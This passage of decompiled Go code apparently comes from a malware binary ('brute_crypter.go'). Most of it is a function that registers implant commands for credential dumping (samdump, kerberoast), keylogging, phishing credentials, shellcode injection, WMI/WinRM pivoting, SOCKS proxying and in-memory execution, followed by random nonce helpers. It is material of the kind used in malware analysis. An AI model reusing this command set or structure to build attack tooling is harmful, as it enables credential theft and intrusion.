  v206[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v208 = runtime.gcWriteBarrier2();
    v207 = (uint8 *)v378;
    *v208 = v378;
    v208[1] = *v206;
  }
  else
  {
    v207 = (uint8 *)v378;
  }
  *v206 = v207;
  v377 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v377 = -18790;
  v209 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "schtquery", 9);
  v209[1] = (_BYTE *)&unk_2;
  v209[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v211 = runtime.gcWriteBarrier2();
    v210 = (uint8 *)v377;
    *v211 = v377;
    v211[1] = *v209;
  }
  else
  {
    v210 = (uint8 *)v377;
  }
  *v209 = v210;
  v376 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v376 = 10675;
  v212 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sharescan", 9);
  v212[1] = (_BYTE *)&unk_2;
  v212[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v214 = runtime.gcWriteBarrier2();
    v213 = (uint8 *)v376;
    *v214 = v376;
    v214[1] = *v212;
  }
  else
  {
    v213 = (uint8 *)v376;
  }
  *v212 = v213;
  v375 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v375 = -6999;
  v215 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "shinject_ex", 11);
  v215[1] = (_BYTE *)&unk_2;
  v215[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v217 = runtime.gcWriteBarrier2();
    v216 = (uint8 *)v375;
    *v217 = v375;
    v217[1] = *v215;
  }
  else
  {
    v216 = (uint8 *)v375;
  }
  *v215 = v216;
  v374 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v374 = -9997;
  v218 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "ps_exvault", 5);
  v218[1] = (_BYTE *)&unk_2;
  v218[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v220 = runtime.gcWriteBarrier2();
    v219 = (uint8 *)v374;
    *v220 = v374;
    v220[1] = *v218;
  }
  else
  {
    v219 = (uint8 *)v374;
  }
  *v218 = v219;
  v373 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v373 = -18753;
  v221 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "switch_profile", 14);
  v221[1] = (_BYTE *)&unk_2;
  v221[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v223 = runtime.gcWriteBarrier2();
    v222 = (uint8 *)v373;
    *v223 = v373;
    v223[1] = *v221;
  }
  else
  {
    v222 = (uint8 *)v373;
  }
  *v221 = v222;
  v372 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v372 = -19543;
  v224 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "timeloopfilepathget, set", 8);
  v224[1] = (_BYTE *)&unk_2;
  v224[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v226 = runtime.gcWriteBarrier2();
    v225 = (uint8 *)v372;
    *v226 = v372;
    v226[1] = *v224;
  }
  else
  {
    v225 = (uint8 *)v372;
  }
  *v224 = v225;
  v371 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v371 = -7782;
  v227 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "preview", 7);
  v227[1] = (_BYTE *)&unk_2;
  v227[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v229 = runtime.gcWriteBarrier2();
    v228 = (uint8 *)v371;
    *v229 = v371;
    v229[1] = *v227;
  }
  else
  {
    v228 = (uint8 *)v371;
  }
  *v227 = v228;
  v370 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v370 = -22953;
  v230 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "lookup", 6);
  v230[1] = (_BYTE *)&unk_2;
  v230[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v232 = runtime.gcWriteBarrier2();
    v231 = (uint8 *)v370;
    *v232 = v370;
    v232[1] = *v230;
  }
  else
  {
    v231 = (uint8 *)v370;
  }
  *v230 = v231;
  v369 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v369 = 29672;
  v233 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "applist", 7);
  v233[1] = (_BYTE *)&unk_2;
  v233[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v235 = runtime.gcWriteBarrier2();
    v234 = (uint8 *)v369;
    *v235 = v369;
    v235[1] = *v233;
  }
  else
  {
    v234 = (uint8 *)v369;
  }
  *v233 = v234;
  v368 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v368 = -23055;
  v236 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "memdump", 7);
  v236[1] = (_BYTE *)&unk_2;
  v236[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v238 = runtime.gcWriteBarrier2();
    v237 = (uint8 *)v368;
    *v238 = v368;
    v238[1] = *v236;
  }
  else
  {
    v237 = (uint8 *)v368;
  }
  *v236 = v237;
  v367 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v367 = -11933;
  v239 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "addpriv", 7);
  v239[1] = (_BYTE *)&unk_2;
  v239[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v241 = runtime.gcWriteBarrier2();
    v240 = (uint8 *)v367;
    *v241 = v367;
    v241[1] = *v239;
  }
  else
  {
    v240 = (uint8 *)v367;
  }
  *v239 = v240;
  v366 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v366 = -6854;
  v242 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "fileinfo", 8);
  v242[1] = (_BYTE *)&unk_2;
  v242[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v244 = runtime.gcWriteBarrier2();
    v243 = (uint8 *)v366;
    *v244 = v366;
    v244[1] = *v242;
  }
  else
  {
    v243 = (uint8 *)v366;
  }
  *v242 = v243;
  v365 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v365 = -20013;
  v245 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "wmiexec", 7);
  v245[1] = (_BYTE *)&unk_2;
  v245[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v247 = runtime.gcWriteBarrier2();
    v246 = (uint8 *)v365;
    *v247 = v365;
    v247[1] = *v245;
  }
  else
  {
    v246 = (uint8 *)v365;
  }
  *v245 = v246;
  v364 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v364 = -1986;
  v248 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "lstree", 6);
  v248[1] = (_BYTE *)&unk_2;
  v248[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v250 = runtime.gcWriteBarrier2();
    v249 = (uint8 *)v364;
    *v250 = v364;
    v250[1] = *v248;
  }
  else
  {
    v249 = (uint8 *)v364;
  }
  *v248 = v249;
  v363 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v363 = -25120;
  v251 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "pstreeWINAPI", 6);
  v251[1] = (_BYTE *)&unk_2;
  v251[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v253 = runtime.gcWriteBarrier2();
    v252 = (uint8 *)v363;
    *v253 = v363;
    v253[1] = *v251;
  }
  else
  {
    v252 = (uint8 *)v363;
  }
  *v251 = v252;
  v362 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v362 = -6983;
  v254 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "kerberoast", 10);
  v254[1] = (_BYTE *)&unk_2;
  v254[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v256 = runtime.gcWriteBarrier2();
    v255 = (uint8 *)v362;
    *v256 = v362;
    v256[1] = *v254;
  }
  else
  {
    v255 = (uint8 *)v362;
  }
  *v254 = v255;
  v361 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v361 = -18118;
  v257 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "icmp_ping", 9);
  v257[1] = (_BYTE *)&unk_2;
  v257[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v259 = runtime.gcWriteBarrier2();
    v258 = (uint8 *)v361;
    *v259 = v361;
    v259[1] = *v257;
  }
  else
  {
    v258 = (uint8 *)v361;
  }
  *v257 = v258;
  v360 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v360 = -9572;
  v260 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "phish_creds", 11);
  v260[1] = (_BYTE *)&unk_2;
  v260[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v262 = runtime.gcWriteBarrier2();
    v261 = (uint8 *)v360;
    *v262 = v360;
    v262[1] = *v260;
  }
  else
  {
    v261 = (uint8 *)v360;
  }
  *v260 = v261;
  v359 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v359 = -12828;
  v263 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "threads", 7);
  v263[1] = (_BYTE *)&unk_2;
  v263[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v265 = runtime.gcWriteBarrier2();
    v264 = (uint8 *)v359;
    *v265 = v359;
    v265[1] = *v263;
  }
  else
  {
    v264 = (uint8 *)v359;
  }
  *v263 = v264;
  v358 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v358 = -7750;
  v266 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "phantom_thread", 14);
  v266[1] = (_BYTE *)&unk_2;
  v266[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v268 = runtime.gcWriteBarrier2();
    v267 = (uint8 *)v358;
    *v268 = v358;
    v268[1] = *v266;
  }
  else
  {
    v267 = (uint8 *)v358;
  }
  *v266 = v267;
  v357 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v357 = -3347;
  v269 = (uint8 **)runtime.mapassign_faststr(
                     &`RTYPE_map[string][]uint8`,
                     v447,
                     "stop_taskget tasksget childclear cfgset childdirectorykill 1234full, netwmi query",
                     9);
  v269[1] = (_BYTE *)&unk_2;
  v269[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v271 = runtime.gcWriteBarrier2();
    v270 = (uint8 *)v357;
    *v271 = v357;
    v271[1] = *v269;
  }
  else
  {
    v270 = (uint8 *)v357;
  }
  *v269 = v270;
  v356 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v356 = -11431;
  v272 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sockstcp_init", 13);
  v272[1] = (_BYTE *)&unk_2;
  v272[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v274 = runtime.gcWriteBarrier2();
    v273 = (uint8 *)v356;
    *v274 = v356;
    v274[1] = *v272;
  }
  else
  {
    v273 = (uint8 *)v356;
  }
  *v272 = v273;
  v355 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v355 = -11175;
  v275 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "socksudp_init", 13);
  v275[1] = (_BYTE *)&unk_2;
  v275[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v277 = runtime.gcWriteBarrier2();
    v276 = (uint8 *)v355;
    *v277 = v355;
    v277[1] = *v275;
  }
  else
  {
    v276 = (uint8 *)v355;
  }
  *v275 = v276;
  v354 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v354 = -11168;
  v278 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "sockettcp_send", 14);
  v278[1] = (_BYTE *)&unk_2;
  v278[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v280 = runtime.gcWriteBarrier2();
    v279 = (uint8 *)v354;
    *v280 = v354;
    v280[1] = *v278;
  }
  else
  {
    v279 = (uint8 *)v354;
  }
  *v278 = v279;
  v353 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v353 = -9895;
  v281 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "socks_stop", 10);
  v281[1] = (_BYTE *)&unk_2;
  v281[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v283 = runtime.gcWriteBarrier2();
    v282 = (uint8 *)v353;
    *v283 = v353;
    v283[1] = *v281;
  }
  else
  {
    v282 = (uint8 *)v353;
  }
  *v281 = v282;
  v352 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v352 = 15320;
  v284 = (uint8 **)runtime.mapassign_faststr(
                     &`RTYPE_map[string][]uint8`,
                     v447,
                     "memhookget envget ropset cfgset envset rop",
                     7);
  v284[1] = (_BYTE *)&unk_2;
  v284[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v286 = runtime.gcWriteBarrier2();
    v285 = (uint8 *)v352;
    *v286 = v352;
    v286[1] = *v284;
  }
  else
  {
    v285 = (uint8 *)v352;
  }
  *v284 = v285;
  v351 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v351 = 11681;
  v287 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "keylogger", 9);
  v287[1] = (_BYTE *)&unk_2;
  v287[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v289 = runtime.gcWriteBarrier2();
    v288 = (uint8 *)v351;
    *v289 = v351;
    v289[1] = *v287;
  }
  else
  {
    v288 = (uint8 *)v351;
  }
  *v287 = v288;
  v350 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v350 = -24005;
  v290 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "samdump", 7);
  v290[1] = (_BYTE *)&unk_2;
  v290[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v292 = runtime.gcWriteBarrier2();
    v291 = (uint8 *)v350;
    *v292 = v350;
    v292[1] = *v290;
  }
  else
  {
    v291 = (uint8 *)v350;
  }
  *v290 = v291;
  v349 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v349 = -7214;
  v293 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "picinject", 9);
  v293[1] = (_BYTE *)&unk_2;
  v293[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v295 = runtime.gcWriteBarrier2();
    v294 = (uint8 *)v349;
    *v295 = v349;
    v295[1] = *v293;
  }
  else
  {
    v294 = (uint8 *)v349;
  }
  *v293 = v294;
  v348 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v348 = -22567;
  v296 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "set_coffargs", 12);
  v296[1] = (_BYTE *)&unk_2;
  v296[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v298 = runtime.gcWriteBarrier2();
    v297 = (uint8 *)v348;
    *v298 = v348;
    v298[1] = *v296;
  }
  else
  {
    v297 = (uint8 *)v348;
  }
  *v296 = v297;
  v347 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v347 = -11597;
  v299 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "scstop", 6);
  v299[1] = (_BYTE *)&unk_2;
  v299[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v301 = runtime.gcWriteBarrier2();
    v300 = (uint8 *)v347;
    *v301 = v347;
    v301[1] = *v299;
  }
  else
  {
    v300 = (uint8 *)v347;
  }
  *v299 = v300;
  v346 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v346 = -14694;
  v302 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "dns_interval", 12);
  v302[1] = (_BYTE *)&unk_2;
  v302[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v304 = runtime.gcWriteBarrier2();
    v303 = (uint8 *)v346;
    *v304 = v346;
    v304[1] = *v302;
  }
  else
  {
    v303 = (uint8 *)v346;
  }
  *v302 = v303;
  v345 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v345 = -3119;
  v305 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "rportfwd(CHANGE)", 8);
  v305[1] = (_BYTE *)&unk_2;
  v305[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v307 = runtime.gcWriteBarrier2();
    v306 = (uint8 *)v345;
    *v307 = v345;
    v307[1] = *v305;
  }
  else
  {
    v306 = (uint8 *)v345;
  }
  *v305 = v306;
  v459 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v459 = -4724;
  v308 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "memexec", 7);
  v308[1] = (_BYTE *)&unk_2;
  v308[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v310 = runtime.gcWriteBarrier2();
    v309 = (uint8 *)v459;
    *v310 = v459;
    v310[1] = *v308;
  }
  else
  {
    v309 = (uint8 *)v459;
  }
  *v308 = v309;
  v458 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v458 = -25204;
  v311 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "memexec_clang", 13);
  v311[1] = (_BYTE *)&unk_2;
  v311[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v313 = runtime.gcWriteBarrier2();
    v312 = (uint8 *)v458;
    *v313 = v458;
    v313[1] = *v311;
  }
  else
  {
    v312 = (uint8 *)v458;
  }
  *v311 = v312;
  v457 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v457 = 11579;
  v314 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C1B0, 3);
  v314[1] = (_BYTE *)&unk_2;
  v314[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v316 = runtime.gcWriteBarrier2();
    v315 = (uint8 *)v457;
    *v316 = v457;
    v316[1] = *v314;
  }
  else
  {
    v315 = (uint8 *)v457;
  }
  *v314 = v315;
  v456 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v456 = -7524;
  v317 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "curl", 4);
  v317[1] = (_BYTE *)&unk_2;
  v317[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v319 = runtime.gcWriteBarrier2();
    v318 = (uint8 *)v456;
    *v319 = v456;
    v319[1] = *v317;
  }
  else
  {
    v318 = (uint8 *)v456;
  }
  *v317 = v318;
  v455 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v455 = -4309;
  v320 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C1B3, 3);
  v320[1] = (_BYTE *)&unk_2;
  v320[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v322 = runtime.gcWriteBarrier2();
    v321 = (uint8 *)v455;
    *v322 = v455;
    v322[1] = *v320;
  }
  else
  {
    v321 = (uint8 *)v455;
  }
  *v320 = v321;
  v454 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v454 = -11853;
  v323 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C102, 3);
  v323[1] = (_BYTE *)&unk_2;
  v323[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v325 = runtime.gcWriteBarrier2();
    v324 = (uint8 *)v454;
    *v325 = v454;
    v325[1] = *v323;
  }
  else
  {
    v324 = (uint8 *)v454;
  }
  *v323 = v324;
  v453 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v453 = -3614;
  v326 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "clear", 5);
  v326[1] = (_BYTE *)&unk_2;
  v326[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v328 = runtime.gcWriteBarrier2();
    v327 = (uint8 *)v453;
    *v328 = v453;
    v328[1] = *v326;
  }
  else
  {
    v327 = (uint8 *)v453;
  }
  *v326 = v327;
  v452 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v452 = -15447;
  v329 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, &unk_84C138, 3);
  v329[1] = (_BYTE *)&unk_2;
  v329[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v331 = runtime.gcWriteBarrier2();
    v330 = (uint8 *)v452;
    *v331 = v452;
    v331[1] = *v329;
  }
  else
  {
    v330 = (uint8 *)v452;
  }
  *v329 = v330;
  v451 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v451 = -25279;
  v332 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "record_screen", 13);
  v332[1] = (_BYTE *)&unk_2;
  v332[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v334 = runtime.gcWriteBarrier2();
    v333 = (uint8 *)v451;
    *v334 = v451;
    v334[1] = *v332;
  }
  else
  {
    v333 = (uint8 *)v451;
  }
  *v332 = v333;
  v450 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v450 = -3421;
  v335 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "net_usesecondshost IPtask_id", 7);
  v335[1] = (_BYTE *)&unk_2;
  v335[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v337 = runtime.gcWriteBarrier2();
    v336 = (uint8 *)v450;
    *v337 = v450;
    v337[1] = *v335;
  }
  else
  {
    v336 = (uint8 *)v450;
  }
  *v335 = v336;
  v449 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v449 = 19123;
  v338 = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "pivot_winrm", 11);
  v338[1] = (_BYTE *)&unk_2;
  v338[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v340 = runtime.gcWriteBarrier2();
    v339 = (uint8 *)v449;
    *v340 = v449;
    v340[1] = *v338;
  }
  else
  {
    v339 = (uint8 *)v449;
  }
  *v338 = v339;
  v448 = (`[2]uint8` *)runtime.newobject(&`RTYPE_[2]uint8`);
  *(_WORD *)v448 = -5556;
  result = (uint8 **)runtime.mapassign_faststr(&`RTYPE_map[string][]uint8`, v447, "disable_hwbp", 12);
  result[1] = (_BYTE *)&unk_2;
  result[2] = (_BYTE *)&unk_2;
  if ( dword_B89DB0 != 0 )
  {
    v344 = runtime.gcWriteBarrier4();
    v342 = (uint8 *)v448;
    *v344 = v448;
    v344[1] = *result;
    v343 = v447;
    v344[2] = (void *)v447;
    v344[3] = (void *)qword_B591D8;
  }
  else
  {
    v342 = (uint8 *)v448;
    v343 = v447;
  }
  *result = v342;
  qword_B591D8 = v343;
  return result;
}


/* ---- main.GenNonce  @ ./brute_crypter.go:187  ---- */
// main.GenNonce
__int64 __golang main.GenNonce(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  __int64 v3; // rbx
  char *v4; // rax
  __int64 v5; // rbx
  char *v6; // rax
  __int64 v8; // rax
  _QWORD *v9; // rax
  _QWORD *v10; // rax
  __int64 v11; // [rsp+0h] [rbp-E0h]
  __int64 v12; // [rsp+8h] [rbp-D8h] BYREF
  __int64 v13; // [rsp+10h] [rbp-D0h] BYREF
  __int64 v14; // [rsp+18h] [rbp-C8h] BYREF
  _BYTE v15[32]; // [rsp+20h] [rbp-C0h] BYREF
  char *v16; // [rsp+40h] [rbp-A0h]
  _QWORD *v17; // [rsp+48h] [rbp-98h]
  _QWORD *v18; // [rsp+50h] [rbp-90h]
  _BYTE v19[8]; // [rsp+58h] [rbp-88h] BYREF
  __int64 *v20; // [rsp+60h] [rbp-80h]
  __int64 v21; // [rsp+68h] [rbp-78h]
  __int64 v22; // [rsp+70h] [rbp-70h]
  _BYTE v23[8]; // [rsp+78h] [rbp-68h] BYREF
  __int64 *v24; // [rsp+80h] [rbp-60h]
  __int64 v25; // [rsp+88h] [rbp-58h]
  __int64 v26; // [rsp+90h] [rbp-50h]
  _BYTE v27[8]; // [rsp+98h] [rbp-48h] BYREF
  __int64 *v28; // [rsp+A0h] [rbp-40h]
  __int64 v29; // [rsp+A8h] [rbp-38h]
  __int64 v30; // [rsp+B0h] [rbp-30h]
  _BYTE v31[8]; // [rsp+B8h] [rbp-28h] BYREF
  __int64 v32; // [rsp+C0h] [rbp-20h]
  __int128 v33; // [rsp+C8h] [rbp-18h]
  _2__QWORDs v34; // 0:kr00_16.16
  _2__QWORDs v35; // 0:kr10_16.16
  _2__QWORDs v36; // 0:kr30_16.16
  _2__QWORDs v37; // 0:kr40_16.16
  _2__QWORDs v38; // 0:kr50_16.16
  _2__QWORDs v39; // 0:kr60_16.16

  while ( (unsigned __int64)v19 <= *(_QWORD *)(v1 + 16) )
    a1 = runtime.morestack_noctxt(a1);
  v31[0] = 0;
  v32 = 0;
  v33 = 0;
  v14 = 2;
  v27[0] = 0;
  v28 = &v14;
  v29 = 1;
  v30 = 1;
  v13 = 130;
  v23[0] = 0;
  v24 = &v13;
  v25 = 1;
  v26 = 1;
  v2 = `math/big.(*Int).exp`(v31, v27, v23, 0, 0);
  v12 = 1;
  v19[0] = 0;
  v20 = &v12;
  v21 = 1;
  v22 = 1;
  `math/big.(*Int).Sub`(v2, v31, v19);
  v36 = `crypto/rand.Int`(qword_B598B0, qword_B598B8, v31);
  v9 = (_QWORD *)v36._0;
  if ( v36._1 != 0 )
  {
    v18 = (_QWORD *)v36._0;
    os.Exit(1);
    v9 = v18;
  }
  if ( v9 != nullptr )
  {
    v37 = `math/big.nat.itoa`(v9[1], v9[2], v9[3], *(unsigned __int8 *)v9, 32);
    v34 = runtime.slicebytetostring(0, v37._0, v37._1);
    v4 = (char *)v34._0;
    v3 = v34._1;
  }
  else
  {
    v3 = 5;
    v4 = "<nil>";
  }
  if ( v3 >= 32 )
    return strings.ToUpper(v4);
  v11 = v3;
  v16 = v4;
  v38 = `crypto/rand.Int`(qword_B598B0, qword_B598B8, v31);
  v10 = (_QWORD *)v38._0;
  if ( v38._1 != 0 )
  {
    v17 = (_QWORD *)v38._0;
    os.Exit(1);
    v10 = v17;
  }
  if ( v10 != nullptr )
  {
    v39 = `math/big.nat.itoa`(v10[1], v10[2], v10[3], *(unsigned __int8 *)v10, 32);
    v35 = runtime.slicebytetostring(v15, v39._0, v39._1);
    v6 = (char *)v35._0;
    v5 = v35._1;
  }
  else
  {
    v5 = 5;
    v6 = "<nil>";
  }
  v8 = runtime.concatstring2(0, v16, v11, v6, v5)._0;
  return strings.ToUpper(v8);
}


/* ---- main.GenRandomBytes  @ ./brute_crypter.go:210  ---- */
// main.GenRandomBytes
__int64 __golang main.GenRandomBytes(__int64 a1)
{
  __int64 v1; // r14
  __int64 v2; // rax
  __int64 i; // rcx
  __int64 v5; // [rsp+30h] [rbp-B0h]
  _DWORD v6[5]; // [rsp+3Ch] [rbp-A4h]
  __int64 v7; // [rsp+50h] [rbp-90h]
  __int64 v8; // [rsp+58h] [rbp-88h]
